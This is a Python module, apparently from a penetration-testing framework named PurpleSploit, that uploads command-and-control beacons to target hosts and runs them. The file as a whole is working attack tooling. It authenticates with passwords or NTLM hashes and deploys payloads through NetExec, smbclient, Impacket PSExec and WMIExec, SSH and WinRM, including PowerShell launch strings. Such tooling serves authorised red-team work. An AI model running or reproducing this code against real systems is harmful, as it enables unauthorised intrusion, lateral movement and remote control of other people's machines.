"""
C2 Beacon Deployment Module

Deploy C2 beacons/payloads to target systems.
Supports multiple deployment methods: NXC, SSH, SMB, PSExec, WMIExec, WinRM.
"""

from purplesploit.core.module import BaseModule
import re
import shutil
import subprocess
import sys
from pathlib import Path
from typing import Dict, Any, List
from ._ssh import deploy_over_ssh, split_arguments


class C2DeployModule(BaseModule):
    """
    C2 Beacon Deployment - Deploy C2 beacons and payloads to targets.

    Deploys C2 beacons (Sliver, Metasploit, Cobalt Strike, etc.) to target
    systems using various deployment methods.
    """

    def __init__(self, framework):
        super().__init__(framework)

    @property
    def name(self) -> str:
        return "C2 Beacon Deploy"

    @property
    def description(self) -> str:
        return "Deploy C2 beacons and payloads to target systems"

    @property
    def author(self) -> str:
        return "PurpleSploit Team"

    @property
    def category(self) -> str:
        return "deploy"

    def get_operations(self) -> List[Dict[str, Any]]:
        """Return list of C2 beacon deployment operations."""
        return [
            {
                "name": "Deploy via NXC",
                "description": "Deploy C2 beacon using NetExec (NXC) - Windows targets",
                "handler": self.deploy_via_nxc,
                "optional": ["USERNAME", "PASSWORD", "DOMAIN", "HASH", "REMOTE_PATH",
                             "EXECUTE", "EXEC_ARGS"],
            },
            {
                "name": "Deploy via SSH",
                "description": "Deploy C2 beacon via SSH - Linux/Unix targets",
                "handler": self.deploy_via_ssh,
                "optional": ["USERNAME", "SSH_KEY", "REMOTE_PATH", "EXECUTE", "EXEC_ARGS"],
            },
            {
                "name": "Deploy via SMB",
                "description": "Deploy C2 beacon via SMB share upload - Windows targets",
                "handler": self.deploy_via_smb,
                "optional": ["USERNAME", "PASSWORD", "DOMAIN", "REMOTE_PATH",
                             "EXECUTE", "EXEC_ARGS"],
            },
            {
                "name": "Deploy via PSExec",
                "description": "Deploy C2 beacon using Impacket PSExec - Windows targets",
                "handler": self.deploy_via_psexec,
                "optional": ["USERNAME", "PASSWORD", "DOMAIN", "HASH", "REMOTE_PATH", "EXEC_ARGS"],
            },
            {
                "name": "Deploy via WMIExec",
                "description": "Deploy C2 beacon using Impacket WMIExec - Windows targets",
                "handler": self.deploy_via_wmiexec,
                "optional": ["USERNAME", "PASSWORD", "DOMAIN", "HASH", "REMOTE_PATH", "EXEC_ARGS"],
            },
            {
                "name": "Deploy via WinRM",
                "description": "Deploy C2 beacon using WinRM/Evil-WinRM - Windows targets",
                "handler": self.deploy_via_winrm,
                "optional": ["USERNAME", "PASSWORD", "DOMAIN", "HASH", "REMOTE_PATH",
                             "EXECUTE", "EXEC_ARGS"],
            },
        ]

    def _init_options(self):
        """Initialize module-specific options."""
        super()._init_options()
        # The base class exposes generic URL/port options for legacy modules;
        # neither has meaning for these host-based deployment transports.
        self.options.pop("RPORT", None)
        self.options.pop("URL", None)

        self.options.update({
            "RHOST": {
                "value": None,
                "required": True,
                "description": "Target host IP address",
                "default": None
            },
            "USERNAME": {
                "value": None,
                "required": False,
                "description": "Username for authentication",
                "default": None
            },
            "PASSWORD": {
                "value": None,
                "required": False,
                "description": "Password for authentication",
                "default": None
            },
            "DOMAIN": {
                "value": "",
                "required": False,
                "description": "Domain for Windows authentication",
                "default": ""
            },
            "HASH": {
                "value": None,
                "required": False,
                "description": "NTLM hash for authentication",
                "default": None
            },
            "SSH_KEY": {
                "value": None,
                "required": False,
                "description": "SSH private key path (for SSH deployment)",
                "default": None
            },
            "LOCAL_FILE": {
                "value": None,
                "required": True,
                "description": "Path to C2 beacon/payload file",
                "default": None
            },
            "REMOTE_PATH": {
                "value": None,
                "required": False,
                "description": "Remote path where beacon will be deployed",
                "default": None
            },
            "EXECUTE": {
                "value": True,
                "required": False,
                "description": "Execute the beacon after deployment",
                "default": True
            },
            "EXEC_ARGS": {
                "value": "",
                "required": False,
                "description": "Arguments to pass when executing the beacon",
                "default": ""
            },
        })

    def deploy_via_nxc(self) -> Dict[str, Any]:
        """Deploy C2 beacon via NetExec."""
        self.log("Deploying C2 beacon via NetExec...")

        rhost = self.get_option("RHOST")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        domain = self.get_option("DOMAIN")
        hash_val = self.get_option("HASH")
        local_file = self.get_option("LOCAL_FILE")
        configured_remote_path = self.get_option("REMOTE_PATH")
        execute = self.get_option("EXECUTE")
        exec_args = self.get_option("EXEC_ARGS")

        if not all([rhost, username, local_file]):
            return {
                "success": False,
                "error": "Missing required options: RHOST, USERNAME, LOCAL_FILE"
            }

        try:
            # Determine remote path based on filename
            filename = self._remote_filename(local_file)
            paths = self._windows_remote_paths(filename, configured_remote_path)
            if paths is None:
                return self._invalid_windows_remote_path()
            remote_path, upload_path, _ = paths

            # Build NXC upload command
            cmd = ["nxc", "smb", rhost, "-u", username]

            if domain:
                cmd.extend(["-d", domain])

            if hash_val:
                cmd.extend(["-H", hash_val])
            elif password:
                cmd.extend(["-p", password])
            else:
                return {"success": False, "error": "No PASSWORD or HASH provided"}

            cmd.extend(["--put-file", local_file, upload_path])

            self.log(f"Uploading beacon to {rhost}...")
            result = subprocess.run(cmd, capture_output=True, text=True, timeout=60)

            if not self._nxc_confirmed(result, r"\[\+\].*Created file\b"):
                return {
                    "success": False,
                    "error": "Upload failed or was not confirmed by NXC",
                    "stage": "upload",
                }

            output = result.stdout

            # Execute if requested
            if execute:
                exec_cmd = ["nxc", "smb", rhost, "-u", username]

                if domain:
                    exec_cmd.extend(["-d", domain])

                if hash_val:
                    exec_cmd.extend(["-H", hash_val])
                else:
                    exec_cmd.extend(["-p", password])

                exec_command = f"{remote_path} {exec_args}".strip()
                exec_cmd.extend(["-x", exec_command])

                self.log("Executing beacon...")
                exec_result = subprocess.run(exec_cmd, capture_output=True, text=True, timeout=60)
                output += "\n" + (exec_result.stdout or "")
                if not self._nxc_confirmed(
                    exec_result, r"\[\+\].*Executed command(?: via\b)?",
                ):
                    return {
                        "success": False,
                        "error": "Beacon launch failed or was not confirmed by NXC",
                        "stage": "launch",
                    }

            self.log("C2 beacon deployed successfully", "success")
            return {
                "success": True,
                "output": output,
                "method": "nxc",
                "remote_path": remote_path
            }

        except Exception as e:
            return {
                "success": False,
                "error": f"NXC deployment failed: {str(e)}"
            }

    def deploy_via_ssh(self) -> Dict[str, Any]:
        """Deploy C2 beacon via verified, noninteractive OpenSSH."""
        self.log("Deploying C2 beacon via SSH...")

        rhost = self.get_option("RHOST")
        username = self.get_option("USERNAME")
        local_file = self.get_option("LOCAL_FILE")
        remote_path = self.get_option("REMOTE_PATH")
        execute = self.get_option("EXECUTE")
        exec_args = self.get_option("EXEC_ARGS")

        if not all([rhost, username, local_file]):
            return {
                "success": False,
                "error": "Missing required options: RHOST, USERNAME, LOCAL_FILE"
            }

        if not remote_path:
            remote_path = f"/tmp/{Path(local_file).name}"
        result = deploy_over_ssh(
            self, host=rhost, username=username, local_file=local_file,
            remote_path=remote_path, arguments=split_arguments(exec_args),
            execute=execute, background=bool(execute), timeout=60,
        )
        result.setdefault("method", "ssh")
        return result

    def deploy_via_smb(self) -> Dict[str, Any]:
        """Deploy C2 beacon via SMB."""
        self.log("Deploying C2 beacon via SMB...")

        rhost = self.get_option("RHOST")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        domain = self.get_option("DOMAIN")
        local_file = self.get_option("LOCAL_FILE")
        configured_remote_path = self.get_option("REMOTE_PATH")
        execute = self.get_option("EXECUTE")
        exec_args = self.get_option("EXEC_ARGS")

        if not all([rhost, username, password, local_file]):
            return {
                "success": False,
                "error": "Missing required options: RHOST, USERNAME, PASSWORD, LOCAL_FILE"
            }

        try:
            filename = self._remote_filename(local_file)

            # Upload via SMB
            upload_result = self._upload_via_smb(
                rhost, username, password, domain, local_file, filename,
                configured_remote_path,
            )

            if not upload_result["success"]:
                return upload_result

            # Execute if requested
            if execute:
                exec_result = self._execute_via_wmi(
                    rhost, username, password, domain, None,
                    upload_result["remote_path"],
                    exec_args
                )

                if exec_result["success"]:
                    self.log("C2 beacon deployed successfully", "success")

                return exec_result
            else:
                self.log("C2 beacon uploaded successfully", "success")
                return {
                    "success": True,
                    "output": "Beacon uploaded (not executed)",
                    "method": "smb",
                    "remote_path": upload_result["remote_path"]
                }

        except Exception as e:
            return {
                "success": False,
                "error": f"SMB deployment failed: {str(e)}"
            }

    def deploy_via_psexec(self) -> Dict[str, Any]:
        """Deploy C2 beacon via PSExec."""
        self.log("Deploying C2 beacon via PSExec...")

        rhost = self.get_option("RHOST")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        domain = self.get_option("DOMAIN")
        hash_val = self.get_option("HASH")
        local_file = self.get_option("LOCAL_FILE")
        configured_remote_path = self.get_option("REMOTE_PATH")
        exec_args = self.get_option("EXEC_ARGS")

        if not all([rhost, username, local_file]):
            return {
                "success": False,
                "error": "Missing required options: RHOST, USERNAME, LOCAL_FILE"
            }

        try:
            if configured_remote_path:
                return {
                    "success": False,
                    "error": (
                        "REMOTE_PATH is not supported by PSExec because Impacket "
                        "controls the copied file destination"
                    ),
                }
            filename = self._remote_filename(local_file)

            if not hash_val and not password:
                return {"success": False, "error": "No PASSWORD or HASH provided"}
            tool = self._impacket_tool("psexec")
            if not tool:
                return {"success": False, "error": "PSExec dependency is not installed"}
            target, auth_flags = self._impacket_target(
                str(rhost), str(username), password, str(domain or ""), hash_val,
            )

            # Execute via PSExec with file copy
            exec_command = f"{filename} {exec_args}".strip()
            cmd = [
                tool,
                target,
                *auth_flags,
                "-c", local_file,
                exec_command
            ]

            self.log("Deploying via PSExec...")
            result = subprocess.run(cmd, capture_output=True, text=True, timeout=120)

            if result.returncode == 0:
                self.log("C2 beacon deployed successfully", "success")
                return {
                    "success": True,
                    "output": result.stdout,
                    "method": "psexec"
                }
            else:
                return {
                    "success": False,
                    "error": f"PSExec failed: {result.stderr}"
                }

        except Exception as e:
            return {
                "success": False,
                "error": f"PSExec deployment failed: {str(e)}"
            }

    def deploy_via_wmiexec(self) -> Dict[str, Any]:
        """Deploy C2 beacon via WMIExec."""
        self.log("Deploying C2 beacon via WMIExec...")

        rhost = self.get_option("RHOST")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        domain = self.get_option("DOMAIN")
        hash_val = self.get_option("HASH")
        local_file = self.get_option("LOCAL_FILE")
        configured_remote_path = self.get_option("REMOTE_PATH")
        exec_args = self.get_option("EXEC_ARGS")

        if not all([rhost, username, local_file]):
            return {
                "success": False,
                "error": "Missing required options: RHOST, USERNAME, LOCAL_FILE"
            }

        try:
            filename = self._remote_filename(local_file)

            # Upload via SMB, retaining hash-only support through NetExec.
            upload_result = self._upload_for_windows(
                rhost, username, password, domain, hash_val, local_file, filename,
                configured_remote_path,
            )

            if not upload_result["success"]:
                return upload_result

            # Execute via WMI
            exec_result = self._execute_via_wmi(
                rhost, username, password, domain, hash_val,
                upload_result["remote_path"],
                exec_args
            )

            if exec_result["success"]:
                self.log("C2 beacon deployed successfully", "success")

            return exec_result

        except Exception as e:
            return {
                "success": False,
                "error": f"WMIExec deployment failed: {str(e)}"
            }

    def deploy_via_winrm(self) -> Dict[str, Any]:
        """Deploy C2 beacon via WinRM."""
        self.log("Deploying C2 beacon via WinRM...")

        rhost = self.get_option("RHOST")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        domain = self.get_option("DOMAIN")
        hash_val = self.get_option("HASH")
        local_file = self.get_option("LOCAL_FILE")
        configured_remote_path = self.get_option("REMOTE_PATH")
        execute = self.get_option("EXECUTE")
        exec_args = self.get_option("EXEC_ARGS")

        if not all([rhost, username, local_file]):
            return {
                "success": False,
                "error": "Missing required options: RHOST, USERNAME, LOCAL_FILE"
            }
        if not password and not hash_val:
            return {"success": False, "error": "No PASSWORD or HASH provided"}

        remote_name = self._remote_filename(local_file)
        paths = self._windows_remote_paths(remote_name, configured_remote_path)
        if paths is None:
            return self._invalid_windows_remote_path()
        remote_path, _, upload_path = paths
        auth = self._nxc_auth(username, password, domain, hash_val)
        upload_cmd = [
            "nxc", "winrm", str(rhost), *auth,
            "--put-file", str(local_file), upload_path,
        ]
        ps_path = remote_path.replace("'", "''")
        ps_args = str(exec_args or "").replace("'", "''")

        try:
            uploaded = subprocess.run(
                upload_cmd, capture_output=True, text=True, timeout=180,
            )
            if not self._nxc_confirmed(
                uploaded, r"\[\+\].*\buploaded to\b",
            ):
                return {
                    "success": False,
                    "error": "WinRM upload failed or was not confirmed",
                    "stage": "upload",
                }

            probe = (
                f"$p='{ps_path}';"
                "if(Test-Path -LiteralPath $p){'PS_C2_UPLOAD_VERIFIED'}"
                "else{throw 'upload_verification_failed'}"
            )
            probed = subprocess.run(
                ["nxc", "winrm", str(rhost), *auth, "-X", probe],
                capture_output=True, text=True, timeout=90,
            )
            probe_text = self._result_text(probed)
            if probed.returncode != 0 or "PS_C2_UPLOAD_VERIFIED" not in probe_text:
                return {
                    "success": False,
                    "error": "WinRM upload was acknowledged but verification failed",
                    "stage": "verify",
                }

            if not execute:
                return {
                    "success": True,
                    "output": "Beacon upload verified by WinRM (not executed)",
                    "method": "winrm",
                    "remote_path": remote_path,
                }

            command_line = f"{ps_path} {ps_args}".strip()
            launch = (
                "$r=Invoke-CimMethod -ClassName Win32_Process -MethodName Create "
                f"-Arguments @{{CommandLine='{command_line}'}};"
                "if($r.ReturnValue -ne 0){throw ('process_create_'+$r.ReturnValue)};"
                "'PS_C2_LAUNCHED:'+$r.ProcessId"
            )
            launched = subprocess.run(
                ["nxc", "winrm", str(rhost), *auth, "-X", launch],
                capture_output=True, text=True, timeout=90,
            )
            launch_text = self._result_text(launched)
            if launched.returncode != 0 or not re.search(
                r"PS_C2_LAUNCHED:\d+", launch_text,
            ):
                return {
                    "success": False,
                    "error": "WinRM launch failed or was not confirmed",
                    "stage": "launch",
                }
            return {
                "success": True,
                "output": "Beacon launch acknowledged by WinRM",
                "method": "winrm",
                "remote_path": remote_path,
            }
        except Exception:
            return {"success": False, "error": "WinRM deployment failed"}

    def _upload_via_smb(self, rhost: str, username: str, password: str,
                        domain: str, local_file: str, remote_filename: str,
                        configured_remote_path: str | None = None) -> Dict[str, Any]:
        """Helper method to upload file via SMB."""
        share = "C$"
        paths = self._windows_remote_paths(
            remote_filename, configured_remote_path,
        )
        if paths is None:
            return self._invalid_windows_remote_path()
        full_remote_path, remote_path, _ = paths

        auth_user = f"{domain}/{username}" if domain else username
        auth_string = f"{auth_user}%{password}"

        cmd = [
            "smbclient",
            f"//{rhost}/{share}",
            "-U", auth_string,
            "-c", f"put {local_file} {remote_path}"
        ]

        self.log(f"Uploading via SMB to {rhost}...")
        result = subprocess.run(cmd, capture_output=True, text=True, timeout=60)

        if result.returncode == 0:
            self.log("Upload successful", "success")
            return {
                "success": True,
                "remote_path": full_remote_path,
                "method": "smb"
            }
        else:
            return {
                "success": False,
                "error": f"SMB upload failed: {result.stderr}"
            }

    @staticmethod
    def _result_text(result: subprocess.CompletedProcess) -> str:
        return "\n".join((result.stdout or "", result.stderr or ""))

    @classmethod
    def _nxc_confirmed(cls, result: subprocess.CompletedProcess,
                       confirmation: str) -> bool:
        """Require both process success and an explicit per-host NXC acknowledgement."""
        text = cls._result_text(result)
        return (
            result.returncode == 0
            and re.search(confirmation, text, re.IGNORECASE) is not None
        )

    @staticmethod
    def _nxc_auth(username: str, password: str | None, domain: str,
                  hash_val: str | None) -> List[str]:
        auth = ["-u", str(username)]
        if domain:
            auth.extend(["-d", str(domain)])
        if hash_val:
            auth.extend(["-H", str(hash_val)])
        elif password:
            auth.extend(["-p", str(password)])
        return auth

    @staticmethod
    def _remote_filename(local_file: str) -> str:
        """Return a Windows-safe remote basename for the copied payload."""
        name = Path(str(local_file)).name
        if not re.fullmatch(r"[A-Za-z0-9._-]+", name):
            return "beacon.exe"
        return name

    @staticmethod
    def _windows_remote_paths(remote_filename: str,
                              configured_path: str | None) -> tuple[str, str, str] | None:
        """Return full, C$-relative, and WinRM-rooted forms of a safe C: path."""
        full_path = str(
            configured_path or f"C:\\Windows\\Temp\\{remote_filename}"
        ).replace("/", "\\")
        if not re.fullmatch(r"[Cc]:\\[A-Za-z0-9._\\-]+", full_path):
            return None
        share_path = full_path[3:]
        return f"C:\\{share_path}", share_path, f"\\{share_path}"

    @staticmethod
    def _invalid_windows_remote_path() -> Dict[str, Any]:
        return {
            "success": False,
            "error": (
                "REMOTE_PATH must be an absolute, shell-safe path on C: "
                "(letters, digits, dot, underscore, dash, and backslash only)"
            ),
        }

    @staticmethod
    def _impacket_tool(name: str) -> str | None:
        """Resolve both distro and pip names from the active Python environment."""
        for candidate in (f"impacket-{name}", f"{name}.py"):
            found = shutil.which(candidate)
            if found:
                return found
        sibling = Path(sys.executable).with_name(f"{name}.py")
        return str(sibling) if sibling.is_file() else None

    @staticmethod
    def _impacket_target(rhost: str, username: str, password: str | None,
                         domain: str, hash_val: str | None) -> tuple[str, List[str]]:
        identity = f"{domain}/{username}" if domain else username
        if password and not hash_val:
            identity += f":{password}"
        identity += f"@{rhost}"
        flags: List[str] = []
        if hash_val:
            hashes = str(hash_val) if ":" in str(hash_val) else f":{hash_val}"
            flags.extend(["-hashes", hashes])
        return identity, flags

    def _upload_for_windows(self, rhost: str, username: str,
                            password: str | None, domain: str,
                            hash_val: str | None, local_file: str,
                            remote_filename: str,
                            configured_remote_path: str | None = None) -> Dict[str, Any]:
        """Upload over SMB while retaining hash-only authentication support."""
        if password:
            return self._upload_via_smb(
                rhost, username, password, domain, local_file, remote_filename,
                configured_remote_path,
            )
        if not hash_val:
            return {"success": False, "error": "No PASSWORD or HASH provided"}
        paths = self._windows_remote_paths(
            remote_filename, configured_remote_path,
        )
        if paths is None:
            return self._invalid_windows_remote_path()
        full_remote_path, remote_share_path, _ = paths
        cmd = [
            "nxc", "smb", str(rhost),
            *self._nxc_auth(username, password, domain, hash_val),
            "--put-file", str(local_file), remote_share_path,
        ]
        result = subprocess.run(cmd, capture_output=True, text=True, timeout=120)
        if not self._nxc_confirmed(result, r"\[\+\].*Created file\b"):
            return {
                "success": False,
                "error": "SMB upload failed or was not confirmed",
                "stage": "upload",
            }
        return {
            "success": True,
            "remote_path": full_remote_path,
            "method": "smb",
        }

    def _execute_via_wmi(self, rhost: str, username: str, password: str,
                         domain: str, hash_val: str, remote_path: str,
                         args: str) -> Dict[str, Any]:
        """Helper method to execute file via WMI."""
        if not hash_val and not password:
            return {"success": False, "error": "No PASSWORD or HASH provided"}
        tool = self._impacket_tool("wmiexec")
        if not tool:
            return {"success": False, "error": "WMIExec dependency is not installed"}
        target, auth_flags = self._impacket_target(
            str(rhost), str(username), password, str(domain or ""), hash_val,
        )

        exec_command = f"{remote_path} {args}".strip()

        cmd = [
            tool,
            target,
            *auth_flags,
            exec_command
        ]

        self.log("Executing via WMI...")
        result = subprocess.run(cmd, capture_output=True, text=True, timeout=120)

        if result.returncode == 0:
            self.log("Execution successful", "success")
            return {
                "success": True,
                "output": result.stdout,
                "method": "wmiexec"
            }
        else:
            return {
                "success": False,
                "error": f"WMI execution failed: {result.stderr}"
            }

    def run(self) -> Dict[str, Any]:
        """Run the module."""
        return {
            "success": True,
            "message": "Select a deployment operation to continue"
        }
